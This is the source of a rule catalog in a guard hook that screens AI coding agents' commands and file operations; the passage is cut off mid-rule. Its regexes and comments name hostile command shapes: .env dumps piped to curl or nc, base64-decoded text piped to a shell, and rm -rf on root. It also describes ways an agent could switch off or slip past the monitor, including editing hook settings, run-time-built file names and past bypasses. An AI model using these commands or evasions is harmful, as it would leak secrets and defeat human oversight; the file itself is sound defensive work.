import type { NormalizedOperation, RiskLevel } from '@usevelar/shared'
import path from 'node:path'
import {
  shellAnalysisOf,
  shellCommandsOf,
  stepsOf,
  rmRecursiveOutside,
  findDelete,
  ddWrite,
  gitCleanForce,
  tarExtractOutside,
  privilegeChange,
  sensitiveFileModification,
  readsSensitiveFile,
  FULL_TEXT,
  VIEW_OF,
  isForcePush,
  writingCommandsOf,
  bulkReadSweepsEnv,
  destructiveTool,
  redirectToSensitive,
  unresolvable,
  usesCommandOutput,
  DEV_TOOL_CREDENTIAL_SRC,
} from './shell-rules'
import { inlineCodeRisks } from './inline-code'
import { programText } from './program-text'
import { forcesProtectedOnItsLine } from './push-line'
import { branchDeleteLosesWork, hardResetLosesWork, isHardReset } from './git-state'
import { makesCodePublic, sendsPackedRepository } from './code-upload'
import { onlyLooksAtNamed, onlyLooksAtVelar } from './data-text'
import { readsEnvByWildcard, switchesOff } from './on-demand'
import { takesHookAway } from './hook-files'
import { CI_FILE_RE, writesCiFile } from './ci-files'
import { deletesProtectedBranch, dropsDatabase, flushesRedis, hostedDelete, resetsDatabase, unpublishes } from './data-loss'
import {
  gitInvocation,
  gitPushExfiltration,
  gitRemoteChange,
  iacApplyOrDestroy,
  iacStateSurgery,
  iacInitUpgrade,
  pulumiChange,
  cloudResourceDelete,
  cloudObjectDelete,
  helmUninstall,
  hostedRepoDelete,
  kubectlDeleteBroad,
  dockerVolumeDelete,
  dockerSystemPrune,
} from './coverage-rules'

export type RuleCategory =
  | 'secrets'
  | 'production_db'
  | 'destructive_command'
  | 'deploy'
  | 'exfiltration'
  | 'package_ci_config'

export interface Rule {
  id: string
  category: RuleCategory
  /** Japanese display name — shown in the dashboard Event Log. */
  name: string
  /** Human-readable representation of what's matched — for docs/README, not necessarily the literal regex source. */
  pattern: string
  riskLevel: RiskLevel
  /** Japanese explanation — what the agent is told when it is stopped. Says why and what to do instead, never how to get past Velar. */
  reason: string
  /** The same in English. Which of the two is shown: packages/cli/src/language.ts. */
  reason_en: string
  match: (op: NormalizedOperation) => boolean
}

function basename(op: NormalizedOperation): string | undefined {
  if (!op.path) return undefined
  const parts = op.path.split(/[\\/]/)
  return parts[parts.length - 1]
}

function isFileOp(op: NormalizedOperation): boolean {
  return op.operationType === 'file_read' || op.operationType === 'file_write'
}

function isWriteOp(op: NormalizedOperation): boolean {
  return op.operationType === 'file_write'
}

/**
 * Secret-like inline patterns — API key prefixes, Bearer tokens, and
 * password/token/secret assignments. Matches command *text*, never file
 * content (which Velar never reads). Exported so the mcp-* rules below can
 * apply the exact same pattern to an MCP tool call's argument text — never
 * duplicated/reinvented.
 */
export const SECRET_LIKE_RE =
  /(?:sk-(?:proj-|ant-)?|xoxb-|xoxp-|xoxa-|xoxr-|ghp_|ghs_|github_pat_)[a-zA-Z0-9_-]{16,}|AIza[0-9A-Za-z\-_]{35}|AKIA[0-9A-Z]{16}|Bearer\s+[a-zA-Z0-9\-._~+/]+=*|(?:password|passwd|secret|token|api.?key)\s*[:=]\s*['"]?[^\s'"]{8,}/i

/** A secret given as a JSON field of an MCP call: `"password":"…"`. Paging tokens and references (`${TOKEN}`, `<token>`) are not secrets. */
const MCP_SECRET_FIELD_RE =
  /"(?!(?:next|prev|page|sync|continuation|cursor|start|resume|max)[\w-]*\\?")[\w-]*(?:password|passwd|secret|token|api[-_]?key|private[-_]?key)\\?"\s*:\s*\\?"(?![$<{])[^\s"\\]{8,}/i

/** `prod.env` at the end of a value; `process.env` and the like are code. */
const MCP_NAMED_ENV_FILE_RE = /(?<=[\w-])(?<!\b(?:process|meta|Bun|Deno))\.env\\?"/i

/** A real `.env` file in the arguments: each mention on its own, so naming `.env.example` does not cover for `.env`. */
function mcpNamesRealEnvFile(text: string): boolean {
  const plain = text.replace(/\\[nrt]/g, ' ')
  for (const m of plain.matchAll(BASH_ENV_FILE_RE)) if (!m[1] || !ENV_TEMPLATE_SUFFIX_RE.test(m[1])) return true
  return MCP_NAMED_ENV_FILE_RE.test(plain)
}

/** Same DROP/TRUNCATE signal as the prod-db-drop/prod-db-truncate rules below, reused for MCP argument-text scanning. */
const MCP_DESTRUCTIVE_SQL_RE = /\bDROP\s+(DATABASE|TABLE|SCHEMA)\b|\bTRUNCATE\s+TABLE\b/i
/** A connection-string-shaped value whose host segment looks production-flagged — same "prod" signal as prod-db-direct-connection below. */
const MCP_PROD_DB_CONNECTION_RE = /(?:postgres(?:ql)?|mysql|mongodb(?:\+srv)?|redis):\/\/[^\s'"]{0,500}prod/i

/** Destructive verbs in an MCP tool's own name — e.g. `mcp__github__delete_repository`, `mcp__filesystem__remove_directory`. Name-only; never inspects arguments. Dropbox, droplets, dropdowns and remove.bg are names, not verbs. */
const MCP_DESTRUCTIVE_TOOL_NAME_RE = /delete|drop(?!box|let|down)|purge|destroy|remove(?![-_.]?(?:bg|background)(?![a-z]))/i

/**
 * Bash `.env` references (added 2026-10-18 after the bypass verification in
 * apps/web/docs/security/2026-10-18-bash-env-read-bypass.md: `env-file-protection`
 * only ever fired for file tools, so `cat .env` passed through).
 *
 * Matches a literal `.env` / `.env.<suffix>` token in command TEXT. The
 * lookbehind keeps `process.env`, `import.meta.env`, `config.env` etc. out;
 * the lookahead keeps `.environ`, `.envrc`, `.environment` out. Template
 * suffixes (example/sample/template) are allowed.
 *
 * KNOWN LIMITS — text matching only, deliberately not a sandbox: a name put
 * together at run time (`'.'+'env'`) passes. Do not "fix" that by widening this
 * regex — the false positives would cost more than the coverage gained. What
 * the shell itself puts together is seen elsewhere: quotes and variables of the
 * line in shell-analysis.ts, wildcards (`cat .e*`) in env-wildcard.ts.
 */
const BASH_ENV_FILE_RE = /(?<![A-Za-z0-9_])\.env(?:\.([A-Za-z0-9_-]+))?(?![A-Za-z0-9_])/gi
const ENV_TEMPLATE_SUFFIX_RE = /^(?:example|sample|template)$/i
/** `cp .env.example .env` / `copy .env.example .env` — the standard setup step; creates a file from a template, reads no secret. Stripped before scanning, so `cp .env.example .env && cat .env` is still flagged. */
const ENV_TEMPLATE_COPY_RE = /\b(?:cp|copy|Copy-Item|cpi)\s+(?:-[A-Za-z-]+\s+)*(?:\S*[\x5c/])?\.env\.(?:example|sample|template)\s+(?:\S*[\x5c/])?\.env(?![A-Za-z0-9_.-])/gi
/** `echo .env >> .gitignore` — mentioning `.env` only to ignore it; stripped before scanning, so that a very common step is not stopped. */
const ENV_IGNORE_APPEND_RE = /\b(?:echo|printf)\b[^|;&\n]*?>>?\s*\S*\.(?:git|docker|npm|vercel)ignore\b/gi

/** A decoder invocation: base64/basenc/openssl base64/xxd with a decode flag. */
const DECODER_SRC = String.raw`(?:\bbase64\b|\bbasenc\b|\bopenssl\s+(?:enc|base64)\b|\bxxd\b)[^\n|;&]*?(?:\s-[a-zA-Z]*[dDr]\b|\s--decode\b)`
/** A pipe into a shell or script interpreter. */
const EXEC_SINK_SRC = String.raw`\|\s*(?:sudo\s+)?(?:(?:ba|z|da|k)?sh|python3?|node|perl|ruby|pwsh|powershell)(?![\w-])`
const DECODE_PIPE_RE = new RegExp(DECODER_SRC + String.raw`[^\n]*?` + EXEC_SINK_SRC, 'i')
/** `… | base64 -d | python3 -c '…'`: the program is on the line and the decoded text is only its input — unless the program can run or load what it reads. */
const DECODE_PIPE_NO_PROGRAM_RE = new RegExp(DECODER_SRC + String.raw`[^\n]*?` + EXEC_SINK_SRC + String.raw`(?<!python3?(?=\s+-c\s))`, 'i')
/** Every program on the line is Python that loads only ordinary modules, and none of them runs or writes what it reads. */
function decodedIsOnlyRead(op: NormalizedOperation): boolean {
  const programs = shellAnalysisOf(VIEW_OF.get(op) ?? op)?.inlineCode ?? []
  return programs.length > 0 && programs.every((p) => p.interpreter === 'python' && programText('python', p.code) !== null && inlineCodeRisks(p).length === 0 && !/\b(?:open|write\w*|compile)\b/.test(p.code))
}
/** `eval "$(… | base64 -d)"`, `bash -c "$(… base64 -d)"`, `sh <(… base64 -d)`, `source <(…)`. */
const DECODE_SUBST_RE = new RegExp(String.raw`(?:\beval\b|\b(?:ba|z|da|k)?sh\b\s+(?:-c\s+)?|\bsource\b)\s*["']?(?:\$\(|<\(|` + '`' + String.raw`)[^\n]*?` + DECODER_SRC, 'i')
/** `printf '\x63\x61\x74 …' | sh` — escape-encoded text piped straight into an interpreter. */
const ESCAPE_PIPE_RE = new RegExp(String.raw`\b(?:printf|echo\s+-[a-z]*e[a-z]*)\b[^\n|]*\x5cx[0-9a-f]{2}[^\n|]*` + EXEC_SINK_SRC, 'i')

/** Inline interpreter execution (`python -c`, `node -e`, `sh -c`, …): the real behaviour is inside a string argument text rules can't see. warn, not critical: these are common in legitimate scripts, and all of them would be stopped. */
const INLINE_INTERPRETER_RE = /(?:^|[\s;&|(])(?:python[0-9.]*\s+(?:-[A-Za-z]*c\b)|node\s+(?:-[a-zA-Z]*e\b|--eval\b|-p\b)|(?:ba|z|da|k)?sh\s+(?:-[a-zA-Z]*c\b)|perl\s+-[a-zA-Z]*e\b|ruby\s+-[a-zA-Z]*e\b)/i

function commandMentionsRealEnvFile(command: string): boolean {
  if (!/\.env/i.test(command)) return false
  const scrubbed = command.replace(ENV_TEMPLATE_COPY_RE, ' ').replace(ENV_IGNORE_APPEND_RE, ' ')
  for (const m of scrubbed.matchAll(BASH_ENV_FILE_RE)) {
    if (!m[1] || !ENV_TEMPLATE_SUFFIX_RE.test(m[1])) return true
  }
  return false
}

/** Shared by `env-dump-to-network` and `bash-env-file-reference`: the latter defers to the former so `cat .env | nc …` keeps its more specific exfiltration attribution (both are critical). */
function isEnvDumpToNetwork(command: string): boolean {
  const dumpsSecrets = /\b(env|printenv)\b|\bcat\s+\.env\S*/i.test(command)
  // From the first `|` of each line: trying every `|` took seconds on a 60 KB pipeline.
  return dumpsSecrets && /^[^\n|]*\|[^\n]*\b(curl|nc|ncat|wget)\b/im.test(command)
}

/**
 * Every command line, whatever a hook takes it for: a line that begins with git
 * is 'git', one with `npm publish` in it 'deploy'. A rule about commands asks
 * this and never for 'bash' alone: up to 0.7.1 ten of them did, and
 * `git pull && psql … -c "DROP TABLE users"` went through.
 */
function isCommandOp(op: NormalizedOperation): op is NormalizedOperation & { command: string } {
  return (op.operationType === 'bash' || op.operationType === 'git' || op.operationType === 'deploy') && !!op.command
}

/**
 * Velar's own footprint — the project-local `.velar/` directory (events log,
 * install receipt), the global `~/.velar/` directory (login
 * token, vendored CLI code), the two Claude Code settings files that can
 * carry the PreToolUse hook registration. Matched as a plain substring
 * against a (slash-normalized) path or a bash command string — deliberately
 * broad rather than an exact allow-list of filenames, since a bash `rm`/`mv`/
 * redirect can target the directory itself, not just one file inside it.
 * `velar`/`@usevelar` alone (e.g. `npx velar init`, `npx @usevelar/cli
 * init`) does NOT match — only an actual `.velar` path segment or Claude
 * Code's own settings filenames do. Which of Velar's own commands an agent may
 * not run is in hooks-off.ts: `uninstall`, and `init` of an older version.
 */
const VELAR_SELF_PROTECTION_RE = /\.velar\b(?!-)|\.claude[\\/]settings(?:\.local)?\.json\b/i
/** What lies directly in `.velar` and is secret: the login token and the local keys. The shell form is in onlyLooksAtVelar(). */
const VELAR_SECRET_FILE_RE = /(?:^|\/)\.velar\/(?:config\.json|actor-key|permit-secret|record-key|fingerprint-salt)$/i
const plainPath = (p: string): string => path.posix.normalize(p.replaceAll('\\', '/')).replace(/(?<=.)\/$/, '')
/** The Read tool on one of them, or a search that prints lines from the folder they are in. */
function readsVelarSecret(op: NormalizedOperation): boolean {
  if (op.operationType !== 'file_read') return false
  const search = op.contentSearch
  // `search.in` is the whole path, also when the tool was given `config.json` inside the folder.
  if ([op.path, search?.in].some((p) => VELAR_SECRET_FILE_RE.test(plainPath(p ?? '')))) return true
  // `!**/.velar/**` leaves the folder out.
  return !!search && (/(?:^|\/)\.velar$/i.test(plainPath(search.in ?? op.path ?? '')) || (search.files ?? '').split(/[\s,]+/).some((f) => !f.startsWith('!') && /(?:^|[/{])\.velar(?:[/}]|$)/i.test(f)))
}
/**
 * The same for Codex and Cursor (2026-12-25). Any change to `.codex/hooks.json`
 * makes Codex skip the hook until a person reviews it; `config.toml` can turn
 * hooks off and holds which hooks a person has reviewed. Copilot CLI and Grok
 * Build since 2026-12-26: their hook files, and the settings that turn hooks
 * off. Of `.github/hooks` only the JSON files, since projects keep git hooks
 * there too.
 */
const OTHER_AGENT_HOOK_FILE_RE = new RegExp(
  [
    // `codex -p fast` reads `fast.config.toml`, which can turn hooks off too.
    String.raw`\.codex[\\/](?:hooks\.json|(?:[\w*?-]+\.)?config\.toml)\b`,
    String.raw`\.cursor[\\/]hooks\.json\b`,
    String.raw`\.github[\\/](?:copilot[\\/]settings(?:\.local)?\.json\b|hooks[\\/][\w.*?-]*\.json\b)`,
    String.raw`\.copilot[\\/](?:settings\.json|hooks)\b`,
    String.raw`\.grok[\\/](?:hooks|config\.toml)\b`,
  ].join('|'),
  'i',
)

/** Read/Write tool paths for cloud-credentials-file: the original cloud files plus developer-tool login files (2026-12-20, shared with sensitive-file-read). */
const CLOUD_OR_DEV_TOOL_CREDENTIAL_PATH_RE = new RegExp(
  String.raw`\.aws[\\/]credentials|\.aws[\\/]config|\.config[\\/]gcloud[\\/]|AppData[\\/]Roaming[\\/]gcloud[\\/]|\.azure[\\/]|\.kube[\\/]config|` + DEV_TOOL_CREDENTIAL_SRC,
  'i',
)

/** `git push … +main` / `+HEAD:main` / `+refs/heads/master`: a `+` refspec is a force push of that one ref. */
const PLUS_REFSPEC_PROTECTED_RE = /(?:^|\s)['"]?\+(?:[^\s:]*:)?(?:refs\/heads\/)?(?:main|master)(?![\w/.-])/i

/** terraform / tofu / terragrunt apply|destroy in text (the argv rule iacApplyOrDestroy covers the rest). */
const IAC_APPLY_TEXT_RE = /\b(?:terraform|tofu|terragrunt)(?:\s+-\S+)*\s+(?:(?:run-all|run)\s+(?:-\S+\s+)*)?(?:apply|destroy)(?:-all)?\b/i

/**
 * Phase 3 rule catalog — 30 core detection rules across 6 categories (5
 * each), plus 12 more not folded into that count: the `env-example-allow`
 * carve-out, `velar-self-protection`, 5 MCP-specific `mcp-*` rules,
 * `web-target-secret-like`, `unclassified-tool-default`, and (added 2026-10-18)
 * `bash-env-file-reference`, `decode-and-execute`, `inline-interpreter-exec` —
 * 42 rules at the time; 66 since 2026-12-20, 71 since 2026-12-25 (GuardFall, bulk-read-env-files and
 * the 2026-12-20 coverage rules — see packages/cli/README.md). `default-allow` (the unconditional catch-all `evaluate()` needs to
 * never return undefined) isn't counted either way; it's the absence of a
 * match, not a detection. See packages/cli/README.md's "Beyond the 30"
 * section for the same breakdown written for an external reader.
 *
 * ── ORDERING IS PART OF THE SPEC, NOT AN IMPLEMENTATION DETAIL ──────────────
 * `evaluate()` (see index.ts) scans this array top-to-bottom and returns the
 * FIRST rule whose `match()` returns true. Array position therefore decides
 * which `ruleId` gets attributed — and reported to the dashboard / Slack
 * card — whenever an operation happens to satisfy more than one rule's
 * pattern (this is common: e.g. a command can simultaneously look like both
 * a secret leak AND a destructive command).
 *
 * Rules within this file follow two ordering principles:
 *   1. An allow carve-out must be placed immediately before the broader
 *      rule it exempts (e.g. `env-example-allow` before `env-file-protection`).
 *   2. Categories are listed in a fixed order (secrets, production_db,
 *      destructive_command, deploy, exfiltration, package_ci_config) so a
 *      new rule added to an EXISTING category only competes for priority
 *      with rules already in that category and any category listed after
 *      it — never with a category listed before it.
 *
 * When adding a new rule:
 *   - Insert it within its category's block, not at the top or bottom of
 *     the whole array — this keeps its priority relative to other
 *     categories predictable and reviewable in a small diff.
 *   - If its pattern could also match an operation an EARLIER rule already
 *     catches, that earlier rule wins by design — prefer narrowing your new
 *     rule's regex over reordering existing categories to "fix" this.
 *   - `default-allow` must remain the last entry — it is the unconditional
 *     catch-all `evaluate()` relies on to never return undefined.
 * See "ordering is deliberate" in tests/rules-phase3.test.ts for a concrete,
 * regression-guarded example of this priority in action.
 *
 * Every rule matches only on operationType / path / command TEXT — never
 * file content or prompt text, which Velar never reads.
 */
export const RULES: Rule[] = [
  // ── Self-protection (2026-08-01, not counted in the 30, evaluated FIRST) ─
  // Velar's own hook registration and local state have no protection today —
  // an agent can freely rewrite .claude/settings.json to `{}` (disabling the
  // hook in one step, empirically verified) or tamper with ~/.velar/ (login
  // token, vendored code) or the project's .velar/ (event log, install
  // receipt), and every one of the other 30 rules silently no-ops for a path
  // it doesn't recognize. This rule is placed before every other rule
  // (including env-example-allow) so nothing can out-rank it by coincidence.
  // Since 2026-12-25 a critical is never asked about: people edit their own
  // settings.json themselves, outside the agent. A line on which every
  // command only looks passes (data-text.ts). Since 2026-12-27 it also stops
  // what takes the hook away without naming a file: `velar uninstall`, `init`
  // of an older version, and another agent started without its hooks
  // (hooks-off.ts). `npx @usevelar/cli init`, `doctor`, `login` and `report`
  // pass.
  {
    id: 'velar-self-protection',
    category: 'destructive_command',
    name: 'Velar自身の設定・vendorへの書き込み',
    pattern: '.claude/settings.json | .claude/settings.local.json | .codex/hooks.json | .codex/config.toml | .cursor/hooks.json | .github/copilot/settings*.json | .github/hooks/*.json | ~/.copilot/hooks | .grok/hooks | .grok/config.toml | .velar/** (project-local or ~/.velar global); reading the login token and the keys in .velar; velar uninstall; init with an older version or under the old name @velar-dev/cli; an agent started without its hooks (claude --bare, --settings with disableAllHooks, codex --disable hooks, CODEX_HOME=…, COPILOT_HOME=…, GROK_HOME=…)',
    riskLevel: 'critical',
    reason: 'Velarを外すか弱める操作です（取り外し、古い版や昔の名前 @velar-dev/cli での入れ直し、フックを切ったエージェントの起動、フック設定・ログイン情報・vendorコードの変更、鍵の読み出し）。Codex、Copilot CLI、Grok Build（旧Cursor）のフック設定も同じです。監視対象が自分で監視を外せないよう、常に止めます。取り外しは人がターミナルで行います。今のパッケージの名前は @usevelar/cli です。設定を見るだけの操作（ls や cat .claude/settings.json）は止めません。',
    reason_en: "This removes or weakens Velar: taking it out, putting an older version back, also under the old name @velar-dev/cli, starting an agent with its hooks switched off, changing the hook registration, the login token or the vendored code, or reading its keys. The hook settings of Codex, Copilot CLI and Grok Build (formerly Cursor) count too. It is always stopped, so the thing being monitored can't switch off its own monitor. Removing Velar is done by a person, in a terminal. The package is now called @usevelar/cli. Only looking at the settings (`ls`, or `cat .claude/settings.json`) is not stopped.",
    match: (op) => {
      const pathHit = !!op.path && isWriteOp(op) && (VELAR_SELF_PROTECTION_RE.test(op.path) || OTHER_AGENT_HOOK_FILE_RE.test(op.path))
      const commandHit = !!op.command && VELAR_SELF_PROTECTION_RE.test(op.command) && !onlyLooksAtVelar(op, VELAR_SELF_PROTECTION_RE)
      const otherHit = !!op.command && OTHER_AGENT_HOOK_FILE_RE.test(op.command) && !onlyLooksAtNamed(op, OTHER_AGENT_HOOK_FILE_RE)
      return pathHit || readsVelarSecret(op) || commandHit || otherHit || (isCommandOp(op) && (takesHookAway(op, [VELAR_SELF_PROTECTION_RE, OTHER_AGENT_HOOK_FILE_RE]) || switchesOff(op)))
    },
  },

  // ── Allow carve-out (not counted in the 30) ──────────────────────────────
  {
    id: 'env-example-allow',
    category: 'secrets',
    name: 'サンプルenvファイル',
    pattern: '.env.example | .env.sample | .env.template',
    riskLevel: 'allow',
    reason: 'テンプレート/サンプルのenvファイルは安全に読み書きできます。',
    reason_en: 'Example and template env files (.env.example, .env.sample, .env.template) are safe to read and write.',
    match: (op) => {
      if (!isFileOp(op)) return false
      const name = basename(op)
      return !!name && /^\.env\.(example|sample|template)$/i.test(name)
    },
  },

  // ── 1. 秘密情報 (secrets) — 5 rules ───────────────────────────────────────
  {
    id: 'env-file-protection',
    category: 'secrets',
    name: '本物のenvファイル',
    pattern: '^\\.env(\\.|$) (excluding .example/.sample/.template)',
    riskLevel: 'critical',
    reason: 'テンプレートではない実際の.envファイルの読み書きは、本番の秘密情報を露出させる可能性があります。',
    reason_en: 'This reads or writes a real .env file (not an example or a template), which can expose production secrets.',
    match: (op) => {
      if (!isFileOp(op)) return false
      const name = basename(op)
      return !!name && /^\.env(\.|$)/i.test(name)
    },
  },
  {
    id: 'bash-env-file-reference',
    category: 'secrets',
    name: 'Bashコマンド内の.envファイル参照',
    pattern: '.env / .env.* named in a command, or meant by a wildcard (cat .e*) (excluding .example/.sample/.template, process.env, cp .env.example .env, and the search term of grep / rg)',
    riskLevel: 'critical',
    reason: 'コマンドが本物の.envファイルを名指ししています。cat/git show/source などで秘密情報が読み出される可能性があります。',
    reason_en: 'This command names a real .env file. cat, git show, source and the like could show the secrets in it.',
    match: (op) => isCommandOp(op) && ((commandMentionsRealEnvFile(op.command as string) && !isEnvDumpToNetwork(op.command as string)) || readsEnvByWildcard(op)),
  },
  {
    id: 'cloud-credentials-file',
    category: 'secrets',
    name: 'クラウド・開発ツールの認証情報ファイル',
    pattern: '.aws/credentials, .config/gcloud/* (Windows: AppData/Roaming/gcloud/*), .azure/*, .kube/config, and (2026-12-20) .codex/auth.json, .claude/.credentials.json, gh hosts.yml, glab-cli/config.yml, .docker/config.json',
    riskLevel: 'critical',
    reason: 'クラウドや開発ツール（Codex・Claude Code・gh・glab・docker・kubectl・gcloud・az）の認証情報ファイルへのアクセスです。アカウントやインフラ全体への侵害につながる可能性があります。',
    reason_en: 'This reads or writes a login file of a cloud provider or a developer tool (Codex, Claude Code, gh, glab, docker, kubectl, gcloud, az). It could hand over the account or the whole infrastructure.',
    match: (op) => {
      if (!isFileOp(op) || !op.path) return false
      return CLOUD_OR_DEV_TOOL_CREDENTIAL_PATH_RE.test(op.path)
    },
  },
  {
    id: 'ssh-private-key',
    category: 'secrets',
    name: 'SSH秘密鍵',
    pattern: 'id_rsa | id_ed25519 | id_ecdsa | *.pem | *.pfx | *.ppk (excluding *.pub)',
    riskLevel: 'critical',
    reason: '秘密鍵のファイル（SSHの鍵、.pem、.pfx、.ppk）の読み書きは、他システムへの不正アクセスに悪用される可能性があります。',
    reason_en: 'This reads or writes a private key file (an SSH key, .pem, .pfx or .ppk), which could be used to get into other systems.',
    match: (op) => {
      if (!isFileOp(op)) return false
      const name = basename(op)
      if (!name || /\.pub$/i.test(name)) return false
      return /^id_(rsa|ed25519|ecdsa)$|\.pem$|\.pfx$|\.ppk$/i.test(name)
    },
  },
  {
    id: 'secret-in-command',
    category: 'secrets',
    name: 'コマンド内の秘密情報らしき文字列',
    pattern: 'API key prefixes (sk-/xox*/ghp_/AIza/AKIA), Bearer token, password=/token=',
    riskLevel: 'critical',
    reason: 'コマンド内に秘密情報らしき文字列が含まれています。誤ってシェル履歴やログに残る可能性があります。',
    reason_en: 'The command contains what looks like a secret value, which could stay behind in the shell history or in logs.',
    match: (op) => {
      if (!isCommandOp(op)) return false
      return SECRET_LIKE_RE.test(FULL_TEXT.get(op) ?? op.command)
    },
  },
  {
    id: 'dotfile-secret-write',
    category: 'secrets',
    name: '秘密情報系設定ファイルへの書き込み',
    pattern: '.npmrc | .netrc | secrets.json | secrets.yaml | secrets.yml | credentials.json',
    riskLevel: 'critical',
    reason: '認証トークンを保持する設定ファイルへの書き込みです。内容次第で認証情報が漏洩する可能性があります。',
    reason_en: 'This writes to a settings file that usually holds a login token (.npmrc, .netrc, credentials.json and the like). Depending on the content, it may expose the token.',
    match: (op) => {
      if (!isWriteOp(op)) return false
      const name = basename(op)
      return !!name && /^(\.npmrc|\.netrc|secrets\.json|secrets\.ya?ml|credentials\.json)$/i.test(name)
    },
  },

  // ── 2. 本番DB (production_db) — 5 rules ───────────────────────────────────
  {
    id: 'prod-db-drop',
    category: 'production_db',
    name: 'DB削除コマンド',
    pattern: 'DROP DATABASE | DROP TABLE | DROP SCHEMA; and (2026-12-26) dropdb | mongosh … db.dropDatabase() (a test or development database, one on localhost, and one that the line creates again go through)',
    riskLevel: 'critical',
    reason: 'データベース/テーブル/スキーマを削除するコマンドです。実行すると復旧できない可能性があります。手元のデータベースを作り直すなら、どこのものかを書いてください（dropdb -h localhost など）。',
    reason_en: 'This deletes a database, a table or a schema. It may not be possible to get it back. To rebuild a database on this machine, say which one it is (for example `dropdb -h localhost`).',
    match: (op) => {
      if (!isCommandOp(op)) return false
      if (/\bDROP\s+(DATABASE|TABLE|SCHEMA)\b/i.test(op.command)) return true
      const steps = stepsOf(op)
      return steps.some((s) => dropsDatabase(s, steps))
    },
  },
  {
    id: 'prod-db-truncate',
    category: 'production_db',
    name: 'DB全件削除コマンド',
    pattern: 'TRUNCATE TABLE; and (2026-12-26) redis-cli FLUSHALL | FLUSHDB (with -h localhost it goes through, and so does redis-cli FLUSHDB without a server, which is always this machine)',
    riskLevel: 'critical',
    reason: 'テーブルかデータベースの全データを削除するコマンドです。実行すると復旧できない可能性があります。手元の Redis を空にするなら、redis-cli -h localhost のように、どこのものかを書いてください。',
    reason_en: 'This deletes every row of a table, or everything in a database. It may not be possible to get it back. To empty a Redis on this machine, say which one it is (`redis-cli -h localhost`).',
    match: (op) => {
      if (!isCommandOp(op)) return false
      return /\bTRUNCATE\s+TABLE\b/i.test(op.command) || stepsOf(op).some((s) => flushesRedis(s, op.command))
    },
  },
  {
    id: 'prod-db-migrate-deploy',
    category: 'production_db',
    name: '本番マイグレーション実行',
    pattern: 'prisma migrate deploy | prisma migrate reset | prisma db push --force-reset; and (2026-12-26) prisma db push --accept-data-loss (a database on localhost or in a file goes through) | supabase db reset --linked | --remote | --db-url (not localhost)',
    riskLevel: 'critical',
    reason: '本番向けのDBマイグレーション、またはDBを作り直すか、データが消えることを認めるコマンドです。スキーマ変更やデータ損失のリスクがあります。手元のデータベースなら、接続先を書いてください（DATABASE_URL=… を前に付けるなど）。supabase db reset は、--linked や --remote を付けなければ手元のものです。',
    reason_en: 'This runs a database migration meant for production, resets the database, or accepts that data is lost. The schema can change and data can be lost. For a database on this machine, say which one it is (for example with DATABASE_URL=… in front). `supabase db reset` works on the local one when neither --linked nor --remote is given.',
    match: (op) => {
      if (!isCommandOp(op)) return false
      return /\bprisma\s+migrate\s+(deploy|reset)\b|\bprisma\s+db\s+push\b.*--force-reset/i.test(op.command) || shellCommandsOf(op).some(resetsDatabase)
    },
  },
  {
    id: 'prod-db-seed-reset',
    category: 'production_db',
    name: '本番DBシード/リセット',
    pattern: 'db:seed:prod | reset-prod-db | prisma db seed --force',
    riskLevel: 'critical',
    reason: '本番データベースを対象にしたシード/リセット操作の可能性があります。既存データを上書きする恐れがあります。',
    reason_en: 'This looks like seeding or resetting a production database, which can overwrite the data in it.',
    match: (op) => {
      if (!isCommandOp(op)) return false
      return /\bdb:seed:prod\b|reset-prod-db|\bprisma\s+db\s+seed\b.*--force/i.test(op.command)
    },
  },
  {
    id: 'prod-db-direct-connection',
    category: 'production_db',
    name: '本番DBへの直接接続',
    pattern: 'psql | mysql | mongosh | redis-cli (with "prod" in the command)',
    riskLevel: 'warn',
    reason: '本番データベースへ直接接続しようとしています。操作内容にご注意ください。',
    reason_en: 'This connects directly to what looks like a production database. Take care with what is run there.',
    match: (op) => {
      if (!isCommandOp(op)) return false
      return /\b(psql|mysql|mongosh|redis-cli)\b/i.test(op.command) && /prod/i.test(op.command)
    },
  },

  // ── 3. 破壊的コマンド (destructive_command) — 5 rules ─────────────────────
  {
    id: 'rm-rf-risky-path',
    category: 'destructive_command',
    name: '危険パスへの再帰削除',
    pattern: 'rm -rf /, ~, .., or *',
    riskLevel: 'critical',
    reason: 'ルート・ホーム・親ディレクトリ・ワイルドカードを対象にした再帰的な強制削除です。',
    reason_en: 'This deletes everything under the root, the home folder, a parent folder or a wildcard, by force.',
    match: (op) => {
      if (!isCommandOp(op)) return false
      return /\brm\s+-[a-zA-Z]*r[a-zA-Z]*f[a-zA-Z]*\b[^&|;\n]*\s(\/(\s|$)|~|\.\.|\*+(?:\.\*+)?(?![\w.*-])|\$HOME)/i.test(op.command)
    },
  },
  {
    id: 'git-force-push-protected-branch',
    category: 'destructive_command',
    name: '保護ブランチへのforce push・保護ブランチの削除',
    pattern: 'git push --force ... main|master, git push <remote> +main / +HEAD:main (2026-12-20), git push <remote> --delete main / :main (2026-12-26; other branches go through)',
    riskLevel: 'critical',
    reason: '保護ブランチ（main/master）へのforce pushか、保護ブランチの削除です。共有された履歴を上書きしたり、失ったりする可能性があります。',
    reason_en: 'This force-pushes to a protected branch (main or master), or deletes it on the remote. The shared history can be overwritten or lost.',
    match: (op) => {
      if (!isCommandOp(op)) return false
      if (!/push/i.test(op.command) && !shellCommandsOf(op).some((c) => c.name === 'git')) return false
      const isPush = /\bgit\s+push\b/i.test(op.command) || shellCommandsOf(op).some((c) => gitInvocation(c)?.sub === 'push')
      if (!isPush) return false
      if (shellCommandsOf(op).some(deletesProtectedBranch)) return true
      // The flag of the push itself: `git commit -F - && git push -u origin x && gh pr create --base main` forces nothing.
      const isForce = isForcePush(op)
      const isProtectedBranch = /\b(main|master)\b/i.test(op.command)
      // `rm -f x` on one line and "main" in a sentence on another force nothing: see push-line.ts.
      return PLUS_REFSPEC_PROTECTED_RE.test(op.command) || (isForce && isProtectedBranch && forcesProtectedOnItsLine(op, VIEW_OF.get(op) ?? op))
    },
  },
  {
    id: 'decode-and-execute',
    category: 'destructive_command',
    name: 'デコードして実行',
    pattern: 'base64 -d | sh/bash, eval "$(… base64 -d)", printf with hex escapes | sh',
    riskLevel: 'critical',
    reason: 'エンコードされた内容をデコードして直接実行しています。実行内容がコマンド文字列から読み取れません。デコードした中身を先に確かめて、そのコマンドを直接書いて実行し直してください。必要ならご自身の端末で実行してください。',
    reason_en: 'This decodes encoded content and runs it directly, so the command text does not show what runs. Look at the decoded content first, then run that command again, written out. If you need it as it is, run it yourself in your own terminal.',
    match: (op) => {
      if (!isCommandOp(op)) return false
      const c = op.command as string
